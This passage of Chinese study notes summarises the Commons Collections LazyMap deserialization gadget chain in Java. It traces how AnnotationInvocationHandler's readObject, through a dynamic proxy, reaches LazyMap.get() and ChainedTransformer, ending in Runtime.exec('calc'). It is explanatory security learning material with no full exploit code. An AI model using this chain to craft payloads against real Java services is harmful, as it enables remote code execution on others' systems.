![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1772971395210-957a1d48-7f3d-44a5-9563-78f275f19263.png)

最终：

+ LazyMap 发现 key 不存在。
+ 调用 ChainedTransformer.transform()。
+ 执行 Runtime.exec("calc")。

## 流程总结
恶意命令执行链和TransformedMap链是一样的

LazyMap链是利用LazyMap.get()方法触发的

AnncationInvocationHandler的invoke方法调用了get方法

利用动态代理来代理LazyMap

AnncationInvocationHandler的readObject方法中调用memberValues.entrySet()，当memberValues为lazyMap的时候，通过动态代理触发invoke方法和其中的get方法

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1774528283410-4048dfc0-1168-4088-a32f-54e1f1c0d59f.png)
